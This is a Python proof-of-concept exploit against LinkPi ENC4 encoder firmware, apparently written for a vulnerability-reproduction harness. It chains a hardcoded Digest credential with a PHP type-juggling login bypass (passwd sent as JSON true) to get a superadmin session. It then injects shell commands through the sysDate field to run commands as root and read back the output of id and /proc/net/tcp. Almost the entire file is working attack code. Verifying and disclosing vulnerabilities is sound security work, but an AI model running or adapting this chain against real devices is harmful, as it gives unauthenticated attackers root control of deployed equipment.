#!/usr/bin/env python3
"""VULN-lph-login-typejuggling-auth-bypass - LinkPi ENC4 (HI3531DV200) 20260930 unauthenticated
authentication bypass via POST /link/User/lph_login -> Link\\Api\\User::lph_login.

Root causes (link/webflex/link/api/user.php, link/webflex/link/api/verify.php):

  1. Type juggling in the password check:
         if($index == -1 || $passwd != $passes[$index]['passwd'])
     `$passwd` comes straight from json_decode($user, true), so it can be the
     JSON boolean `true`.  In PHP 8 `true != "<non-empty md5 hex>"` is false
     (the string is cast to bool true), so the password check passes for ANY
     existing account (admin / superadmin) without knowing its password.

  2. The HTTP Digest gate that protects /link/User/lph_login uses a credential
     that is hardcoded in verify.php:
         $user = ['admin'=>'admin'];   // parse_verify() -> $H1 = user:realm:password
     It is never read from /link/config/passwd.json, so it stays valid even if
     the admin password was changed.

The endpoint therefore returns a fresh API session for `superadmin` (whose
password is not known and its md5 hash does not crack with common wordlists),
consisting of the L-HASH / P-HASH / H-HASH headers plus PHPSESSID.  With those
the attacker calls authenticated Link\\Api methods through the *normal* gated
route /link/<Class>/<func> (rewrite sets verify=true&login=true) -- e.g.
System::get_ntpd (privileged read) and System::set_sys_date
(`exec("/link/bin/rtc -s time ".$time1." '".$time2."'")`, unescaped $time1
from the JSON body) for root command execution.

Note: the set_sys_date command sink already had a separate unauthenticated
route (the monitor.php dispatcher, VULN-monitor-api-auth-bypass-rce); here it
is used only as post-authentication impact proof for the independent
authentication bypass.

Every request carries X-Repro-Nonce (environment REPRO_NONCE).

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
"""
import argparse
import hashlib
import json
import os
import re
import sys
import time
import traceback
import urllib.error
import urllib.request
import uuid

DIGEST_REALM = "lph_http"
DIGEST_USER = "admin"
DIGEST_PASS = "admin"  # hardcoded in link/api/verify.php parse_verify()


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def md5(s):
    return hashlib.md5(s.encode("utf-8")).hexdigest()


def digest_header(method, uri, dnonce="5f4e3d2c1b0a9988", nc="00000001", cnonce="lpcnonce01"):
    """Build the exact Digest header parse_verify() expects.

    parse_verify() recomputes
        md5(md5(user:realm:pass) : nonce : nc : cnonce : qop : md5(METHOD:uri))
    with realm=lph_http and password=admin (hardcoded).
    """
    h1 = md5("%s:%s:%s" % (DIGEST_USER, DIGEST_REALM, DIGEST_PASS))
    h2 = md5("%s:%s" % (method, uri))
    resp = md5("%s:%s:%s:%s:%s:%s" % (h1, dnonce, nc, cnonce, "auth", h2))
    return ('Digest username="%s", realm="%s", nonce="%s", uri="%s", '
            'qop=auth, nc=%s, cnonce="%s", response="%s"'
            % (DIGEST_USER, DIGEST_REALM, dnonce, uri, nc, cnonce, resp))


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    """Return (status, headers_dict, body_text). Never raises; no proxy; carries nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def decode_proc_addr(addr):
    ip_hex, port_hex = addr.split(":")
    raw = bytes.fromhex(ip_hex)
    return ".".join(str(b) for b in raw[::-1]), int(port_hex, 16)


def parse_established_clients(proc_tcp_text, local_port=80):
    out = []
    for line in proc_tcp_text.splitlines():
        f = line.split()
        if len(f) < 4 or not re.fullmatch(r"\d+:", f[0]):
            continue
        try:
            lip, lport = decode_proc_addr(f[1])
            rip, rport = decode_proc_addr(f[2])
        except Exception:
            continue
        if f[3] == "01" and lport == local_port:
            out.append((lip, lport, rip, rport))
    return out


def api_route_call(base, class_name, func, payload_obj, session_headers=None, digest=True):
    """POST /link/<Class>/<func> (nginx rewrite -> monitor.php?class&func&verify=true&login=true)."""
    path = "/link/%s/%s" % (class_name, func)
    headers = {"Content-Type": "application/json"}
    if session_headers:
        headers.update(session_headers)
    if digest:
        headers["Authorization"] = digest_header("POST", path)
    body = json.dumps(payload_obj).encode("utf-8")
    return http_request(base + path, method="POST", headers=headers, data=body)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    ns = re.sub(r"[^A-Za-z0-9_]", "_", nonce() or "NOENV")
    rand = uuid.uuid4().hex[:8]
    marker = "LPHAUTH_%s_%s" % (ns, rand)
    rce_file = "%s.txt" % marker
    src_file = "%s_src.txt" % marker

    # 1. control: UI pages are gated by link/session.php
    st, hdrs, body = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php redirects to /login.php (session gate exists)",
               st in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st, loc))

    # 2. control: the login API route is protected by the HTTP Digest gate
    path_login = "/link/User/lph_login"
    st, hdrs, body = http_request(
        base + path_login, method="POST",
        headers={"Content-Type": "application/json"},
        data=json.dumps({"username": "superadmin", "passwd": md5("whatever")}).encode("utf-8"))
    checks.add("control: POST /link/User/lph_login without Digest header -> 401",
               st == 401 and ("认证失败" in body or "Authentication failed" in body),
               "HTTP %s body=%r" % (st, body.strip()[:120]))

    # 3. control: with the (hardcoded) Digest credential but a wrong password the API refuses
    st, hdrs, body = http_request(
        base + path_login, method="POST",
        headers={"Content-Type": "application/json",
                 "Authorization": digest_header("POST", path_login)},
        data=json.dumps({"username": "superadmin", "passwd": "wrong-" + rand}).encode("utf-8"))
    checks.add("control: Digest + wrong password for superadmin -> 用户名密码错误",
               st == 200 and '"error"' in body and "用户名密码错误" in body,
               "HTTP %s body=%r" % (st, body.strip()[:160]))

    # 4. TRIGGER: same request with JSON boolean true instead of a password
    st, hdrs, body = http_request(
        base + path_login, method="POST",
        headers={"Content-Type": "application/json",
                 "Authorization": digest_header("POST", path_login)},
        data=json.dumps({"username": "superadmin", "passwd": True}).encode("utf-8"))
    session = {}
    login_ok = False
    try:
        j = json.loads(body)
        if j.get("status") == "success" and isinstance(j.get("data"), dict):
            session = j["data"]
            login_ok = all(re.fullmatch(r"[0-9a-f]{40}", str(session.get(k, ""))) for k in ("L-HASH", "P-HASH", "H-HASH"))
            login_ok = login_ok and str(session.get("Cookie", "")).startswith("PHPSESSID=")
    except Exception:
        pass
    checks.add("trigger: Digest + passwd=true (JSON bool) logs in as superadmin without its password",
               st == 200 and login_ok,
               "HTTP %s status=success=%s keys=%s" % (st, login_ok, sorted(session.keys())))
    if not login_ok:
        if args.json:
            print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))
        finish("FAIL", "lph_login type juggling did not return a session")

    sess_headers = {
        "Cookie": session["Cookie"],
        "L-HASH": session["L-HASH"],
        "P-HASH": session["P-HASH"],
        "H-HASH": session["H-HASH"],
    }
    evidence_parts.append("POST /link/User/lph_login passwd=true -> session %s" % session["Cookie"].split("=", 1)[0] + "=...")

    # 5. control: the normal gated route rejects Digest-only callers (no API session)
    st_c, _, body_c = api_route_call(base, "System", "get_ntpd", {}, session_headers=None)
    checks.add("control: POST /link/System/get_ntpd with Digest only -> 请先登录",
               st_c == 200 and '"error"' in body_c and "请先登录" in body_c,
               "HTTP %s body=%r" % (st_c, body_c.strip()[:140]))

    # 6. authenticated read with the forged session (Digest + L/P/H headers + PHPSESSID)
    st_a, _, body_a = api_route_call(base, "System", "get_ntpd", {}, session_headers=sess_headers)
    ntp_ok = False
    try:
        j = json.loads(body_a)
        ntp_ok = j.get("status") == "success" and isinstance(j.get("data"), dict) and bool(j["data"].get("server"))
    except Exception:
        pass
    checks.add("auth: forged session reaches authenticated Link\\Api\\System::get_ntpd",
               st_a == 200 and ntp_ok,
               "HTTP %s body=%r" % (st_a, body_a.strip()[:160]))
    if ntp_ok:
        evidence_parts.append("get_ntpd -> %r" % body_a.strip()[:80])

    # 7. impact: authenticated System::set_sys_date command injection -> root readback
    sysdate = ("2026/01/01/00:00:00; echo %s > /link/config/%s; id >> /link/config/%s; "
               "cat /proc/net/tcp > /link/config/%s; #/5/6" % (marker, rce_file, rce_file, src_file))
    st_r, _, body_r = api_route_call(base, "System", "set_sys_date",
                                      {"sysDate": sysdate}, session_headers=sess_headers)
    st_rb, _, rb = http_request(base + "/config/" + rce_file)
    rb_ok = st_rb == 200 and marker in rb and "uid=0(root)" in rb
    checks.add("impact: authenticated System::set_sys_date exec -> root uid readback",
               st_r == 200 and '"success"' in body_r and rb_ok,
               "trigger HTTP %s readback HTTP %s body=%r" % (st_r, st_rb, rb.strip()[:160]))
    if rb_ok:
        evidence_parts.append("GET /config/%s -> %r" % (rce_file, rb.strip().replace("\n", " ")[:100]))

    # 8. source: container-side /proc/net/tcp shows the client is not loopback
    st_s, _, proc_tcp = http_request(base + "/config/" + src_file)
    conns = parse_established_clients(proc_tcp, 80) if st_s == 200 else []
    non_loop = [c for c in conns if c[2] not in ("127.0.0.1", "0.0.0.0")]
    checks.add("source: request arrives from a non-loopback client (container /proc/net/tcp)",
               st_s == 200 and bool(non_loop),
               "native HTTP %s established on :80 -> %r" % (st_s, conns[:4]))
    if non_loop:
        evidence_parts.append("container-side source %s" % non_loop[0][2])

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        # Wait one dumpcap flush interval before exiting: repro-verify stops and
        # archives the capture immediately after this process returns, and on this
        # macOS host capture-pcap.sh stop cannot signal the dumpcap process (its
        # pid check needs /proc).  Without the wait the archived pcap is missing
        # the last requests of this run.
        time.sleep(1.5)
        finish("PASS", "; ".join(evidence_parts) or
               "lph_login type juggling -> session -> authenticated System::set_sys_date root exec")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
